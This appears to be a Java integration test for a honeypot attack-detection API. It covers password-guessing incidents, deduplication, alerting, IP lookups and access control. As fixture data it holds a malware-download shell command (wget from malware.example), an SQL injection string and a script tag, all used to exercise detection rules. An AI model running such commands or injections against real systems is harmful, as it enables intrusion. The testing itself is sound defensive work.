package com.straja.incident.attack;

import static com.github.tomakehurst.wiremock.client.WireMock.aResponse;
import static com.github.tomakehurst.wiremock.client.WireMock.containing;
import static com.github.tomakehurst.wiremock.client.WireMock.equalTo;
import static com.github.tomakehurst.wiremock.client.WireMock.getRequestedFor;
import static com.github.tomakehurst.wiremock.client.WireMock.postRequestedFor;
import static com.github.tomakehurst.wiremock.client.WireMock.urlEqualTo;
import static org.assertj.core.api.Assertions.assertThat;
import static org.awaitility.Awaitility.await;
import static org.hamcrest.Matchers.contains;
import static org.hamcrest.Matchers.containsString;
import static org.hamcrest.Matchers.everyItem;
import static org.hamcrest.Matchers.hasItem;
import static org.hamcrest.Matchers.hasSize;
import static org.hamcrest.Matchers.is;
import static org.hamcrest.Matchers.startsWith;
import static org.springframework.security.test.web.servlet.request.SecurityMockMvcRequestPostProcessors.jwt;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.delete;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

import java.time.Duration;
import java.time.Instant;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.Future;
import java.util.stream.Collectors;
import java.util.stream.IntStream;

import com.github.tomakehurst.wiremock.client.WireMock;
import com.straja.incident.IntegrationTest;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.http.MediaType;
import org.springframework.jdbc.core.JdbcTemplate;
import org.springframework.security.core.authority.SimpleGrantedAuthority;
import org.springframework.security.test.web.servlet.request.SecurityMockMvcRequestPostProcessors.JwtRequestPostProcessor;
import org.springframework.test.web.servlet.ResultActions;

class AttackApiIT extends IntegrationTest {

    private static final String IP = "203.0.113.50";

    @Autowired
    JdbcTemplate jdbc;
    @Autowired
    AttackerLookup lookup;
    @Autowired
    AttackHousekeeping housekeeping;

    @BeforeEach
    void clean() {
        jdbc.update("delete from security_events");
        jdbc.update("delete from attacker_ips");
        jdbc.update("update incidents set status = 'RESOLVED' where type = 'ATTACK'");
        TELEGRAM.stubFor(WireMock.post(urlEqualTo(TOKEN_PATH)).willReturn(aResponse().withStatus(200)
                .withHeader("Content-Type", "application/json")
                .withBody("{\"access_token\":\"it-access-token\",\"token_type\":\"Bearer\",\"expires_in\":300}")));
    }

    @Test
    void passwordGuessingOpensOneIncidentAndASecondBatchAddsNoOther() throws Exception {
        send(logins("a", 9)).andExpect(status().isOk()).andExpect(jsonPath("$.stored").value(9));
        openAttacks().andExpect(jsonPath("$.totalElements").value(0));

        // The tenth login arrives in another batch: the window reaches back into the stored events.
        send(logins("b", 1)).andExpect(jsonPath("$.stored").value(1));
        openAttacks().andExpect(jsonPath("$.totalElements").value(1))
                .andExpect(jsonPath("$.content[0].title").value("Password guessing from " + IP))
                .andExpect(jsonPath("$.content[0].type").value("ATTACK"))
                .andExpect(jsonPath("$.content[0].source").value("HONEYPOT"))
                .andExpect(jsonPath("$.content[0].mitreTechnique").value("T1110.001"))
                .andExpect(jsonPath("$.content[0].srcIp").value(IP))
                .andExpect(jsonPath("$.content[0].ruleId").value("password-guessing"));

        send(logins("c", 20));
        openAttacks().andExpect(jsonPath("$.totalElements").value(1));
    }

    @Test
    void aBatchSentAgainStoresNothing() throws Exception {
        String batch = logins("same", 5);
        send(batch).andExpect(jsonPath("$.stored").value(5)).andExpect(jsonPath("$.ignored").value(0));
        send(batch).andExpect(jsonPath("$.stored").value(0)).andExpect(jsonPath("$.ignored").value(5));

        mvc.perform(get("/api/attacks/events").with(viewer())).andExpect(jsonPath("$.totalElements").value(5));
    }

    @Test
    void concurrentBatchesOfOneAttackerOpenExactlyOneIncident() throws Exception {
        List<Future<Integer>> answers = new ArrayList<>();
        try (ExecutorService pool = Executors.newFixedThreadPool(8)) {
            for (int i = 0; i < 8; i++) {
                String batch = logins("t" + i + "-", 12);
                answers.add(pool.submit(() -> send(batch).andReturn().getResponse().getStatus()));
            }
            for (Future<Integer> answer : answers) {
                assertThat(answer.get()).isEqualTo(200);
            }
        }
        openAttacks().andExpect(jsonPath("$.totalElements").value(1));
        mvc.perform(get("/api/attacks/events").with(viewer())).andExpect(jsonPath("$.totalElements").value(96));
    }

    @Test
    void onlyRulesWithNotifySendAMessage() throws Exception {
        send(batch(event("quiet", "LOGIN_SUCCEEDED", "\"username\":\"pi\"", Instant.now())));
        send(batch(event("loud", "COMMAND", "\"command\":\"cd /tmp; wget http://malware.example/x\"", Instant.now())));

        openAttacks().andExpect(jsonPath("$.content[*].ruleId", contains("malware-download", "break-in")));
        await().atMost(Duration.ofSeconds(10)).untilAsserted(() -> TELEGRAM.verify(1,
                postRequestedFor(urlEqualTo(TELEGRAM_PATH)).withRequestBody(containing("Downloading harmful software"))));
        TELEGRAM.verify(0, postRequestedFor(urlEqualTo(TELEGRAM_PATH)).withRequestBody(containing("guessed password")));
    }

    @Test
    void attackersAreLookedUpAndKnownOnesOpenAnIncident() throws Exception {
        intelAnswers(200, "{\"ip\":\"" + IP + "\",\"riskScore\":88,\"riskLevel\":\"HIGH\",\"countryCode\":\"NL\","
                + "\"asn\":\"AS1\",\"networkOwner\":\"Example\",\"sources\":[]}");
        send(logins("a", 1));
        lookup.run();
        lookup.run();

        TELEGRAM.verify(1, getRequestedFor(urlEqualTo("/internal/intel/ip/" + IP))
                .withHeader("Authorization", equalTo("Bearer it-access-token")));
        openAttacks().andExpect(jsonPath("$.content[*].ruleId", contains("known-attacker")));
        mvc.perform(get("/api/attacks/summary").with(viewer()))
                .andExpect(jsonPath("$.topAttackers[0].countryCode").value("NL"))
                .andExpect(jsonPath("$.topAttackers[0].riskScore").value(88))
                .andExpect(jsonPath("$.topCountries[0].attackers").value(1));
    }

    @Test
    void aFailedLookupWaitsAndAPrivateAddressIsNeverAskedAgain() throws Exception {
        intelAnswers(503, "{}");
        send(logins("a", 1));
        lookup.run();
        lookup.run();
        TELEGRAM.verify(1, getRequestedFor(urlEqualTo("/internal/intel/ip/" + IP)));

        jdbc.update("update attacker_ips set next_attempt_at = '2000-01-01'");
        intelAnswers(422, "{}");
        lookup.run();
        jdbc.update("update attacker_ips set next_attempt_at = '2000-01-01'");
        lookup.run();
        TELEGRAM.verify(2, getRequestedFor(urlEqualTo("/internal/intel/ip/" + IP)));
    }

    @Test
    void summaryCountsAndKeepsGuessesApartByCase() throws Exception {
        send(batch(event("1", "LOGIN_FAILED", "\"username\":\"admin\",\"password\":\"a\"", Instant.now()),
                event("2", "LOGIN_FAILED", "\"username\":\"admin\",\"password\":\"b\"", Instant.now()),
                event("3", "LOGIN_SUCCEEDED", "\"username\":\"Admin\",\"password\":\"b\"", Instant.now()),
                event("4", "CONNECTION", "\"sessionId\":\"s\"", Instant.now().minus(Duration.ofDays(3)))));

        mvc.perform(get("/api/attacks/summary?window=24h").with(viewer()))
                .andExpect(jsonPath("$.events").value(3))
                .andExpect(jsonPath("$.attackers").value(1))
                .andExpect(jsonPath("$.loginsTried").value(3))
                .andExpect(jsonPath("$.loginsSucceeded").value(1))
                .andExpect(jsonPath("$.timeline", hasSize(24)))
                .andExpect(jsonPath("$.timeline[23].events").value(3))
                .andExpect(jsonPath("$.topUsernames[0].value").value("admin"))
                .andExpect(jsonPath("$.topUsernames[0].count").value(2))
                .andExpect(jsonPath("$.topUsernames", hasSize(2)));
        mvc.perform(get("/api/attacks/summary?window=7d").with(viewer())).andExpect(jsonPath("$.events").value(4));
        mvc.perform(get("/api/attacks/summary?window=1y").with(viewer())).andExpect(status().isBadRequest());
    }

    @Test
    void practiceGoesThroughEverythingButStaysApartFromRealData() throws Exception {
        send(logins("real", 2));
        mvc.perform(post("/api/attacks/practice").with(analyst())).andExpect(status().isNoContent());
        mvc.perform(post("/api/attacks/practice").with(analyst())).andExpect(status().isNoContent());

        mvc.perform(get("/api/attacks/status").with(viewer()))
                .andExpect(jsonPath("$.honeypotEvents").value(2))
                .andExpect(jsonPath("$.rulesProblem").isEmpty())
                .andExpect(jsonPath("$.rules[*].id", hasItem("staying-in")));
        openAttacks().andExpect(jsonPath("$.content[*].source", everyItem(is("SIMULATION"))))
                .andExpect(jsonPath("$.content[*].title", everyItem(startsWith("Practice: "))))
                .andExpect(jsonPath("$.content[*].ruleId", org.hamcrest.Matchers.hasItems("password-guessing",
                        "many-usernames", "break-in", "malware-download", "staying-in", "known-attacker")));
        mvc.perform(get("/api/attacks/summary?source=SIMULATION").with(viewer()))
                .andExpect(jsonPath("$.attackers").value(5))
                .andExpect(jsonPath("$.topAttackers[0].ip").value("198.51.100.7"));

        mvc.perform(delete("/api/attacks/practice").with(analyst())).andExpect(status().isNoContent());
        openAttacks().andExpect(jsonPath("$.totalElements").value(0));
        mvc.perform(get("/api/attacks/status").with(viewer()))
                .andExpect(jsonPath("$.honeypotEvents").value(2)).andExpect(jsonPath("$.practiceEvents").value(0));
    }

    @Test
    void quietIncidentsCloseThemselvesAndOldEventsAreDeleted() throws Exception {
        send(logins("a", 10));
        housekeeping.run();
        openAttacks().andExpect(jsonPath("$.totalElements").value(1));

        jdbc.update("update incidents set last_seen_at = '2000-01-01' where type = 'ATTACK' and status <> 'RESOLVED'");
        jdbc.update("update security_events set occurred_at = '2000-01-01'");
        housekeeping.run();
        openAttacks().andExpect(jsonPath("$.totalElements").value(0));
        assertThat(jdbc.queryForObject("select count(*) from security_events", Long.class)).isZero();
    }

    @Test
    void absurdAttackerInputIsStoredAndNeverBlocksABatch() throws Exception {
        String huge = "\"username\":\"' OR 1=1 --\",\"password\":\"" + "p".repeat(10_000) + "\"";
        send(batch(event("huge", "LOGIN_FAILED", huge, Instant.now().plus(Duration.ofDays(400))),
                event("nul", "COMMAND", "\"command\":\"a\\u0000b \\ud83d\\ude00 <script>\"", Instant.now())))
                .andExpect(status().isOk()).andExpect(jsonPath("$.stored").value(2));

        mvc.perform(get("/api/attacks/events?ip=" + IP).with(viewer()))
                .andExpect(jsonPath("$.totalElements").value(2))
                .andExpect(jsonPath("$.content[*].command", hasItem(containsString("<script>"))));
        mvc.perform(get("/api/attacks/events?ip=not-an-ip").with(viewer())).andExpect(status().isUnprocessableContent());
    }

    @Test
    void onlyTheHoneypotMaySendAndOnlyAnalystsMayPractise() throws Exception {
        String body = logins("x", 1);
        mvc.perform(post("/api/ingest/events").contentType(MediaType.APPLICATION_JSON).content(body))
                .andExpect(status().isUnauthorized());
        mvc.perform(post("/api/ingest/events").with(user("admin", "ADMIN", "ANALYST", "VIEWER"))
                .contentType(MediaType.APPLICATION_JSON).content(body)).andExpect(status().isForbidden());
        mvc.perform(post("/api/ingest/events").with(monitorService())
                .contentType(MediaType.APPLICATION_JSON).content(body)).andExpect(status().isForbidden());
        mvc.perform(get("/api/attacks/events").with(honeypot())).andExpect(status().isForbidden());
        mvc.perform(get("/api/incidents").with(honeypot())).andExpect(status().isForbidden());
        mvc.perform(post("/api/attacks/practice").with(viewer())).andExpect(status().isForbidden());
        mvc.perform(delete("/api/attacks/practice").with(viewer())).andExpect(status().isForbidden());
        mvc.perform(get("/api/attacks/status")).andExpect(status().isUnauthorized());
        send("{\"events\":[]}").andExpect(status().isBadRequest());
    }

    private ResultActions send(String body) throws Exception {
        return mvc.perform(post("/api/ingest/events").with(honeypot()).contentType(MediaType.APPLICATION_JSON).content(body));
    }

    private ResultActions openAttacks() throws Exception {
        return mvc.perform(get("/api/incidents?status=OPEN&type=ATTACK&size=50").with(viewer())).andExpect(status().isOk());
    }

    private static void intelAnswers(int status, String body) {
        TELEGRAM.stubFor(WireMock.get(urlEqualTo("/internal/intel/ip/" + IP)).willReturn(aResponse().withStatus(status)
                .withHeader("Content-Type", "application/json").withBody(body)));
    }

    private static JwtRequestPostProcessor honeypot() {
        return jwt().jwt(token -> token.claim("preferred_username", "service-account-honeypot-shipper")
                .claim("azp", "honeypot-shipper")).authorities(new SimpleGrantedAuthority("PERM_events.ingest"));
    }

    private static String logins(String prefix, int count) {
        Instant start = Instant.now().minusSeconds(60);
        return batch(IntStream.range(0, count).mapToObj(i -> event(prefix + i, "LOGIN_FAILED",
                "\"username\":\"root\",\"password\":\"p" + i + "\"", start.plusSeconds(i))).toArray(String[]::new));
    }

    private static String batch(String... events) {
        return List.of(events).stream().collect(Collectors.joining(",", "{\"events\":[", "]}"));
    }

    private static String event(String key, String type, String fields, Instant at) {
        return "{\"key\":\"" + key + "\",\"type\":\"" + type + "\",\"srcIp\":\"" + IP + "\"," + fields
                + ",\"occurredAt\":\"" + at + "\"}";
    }
}
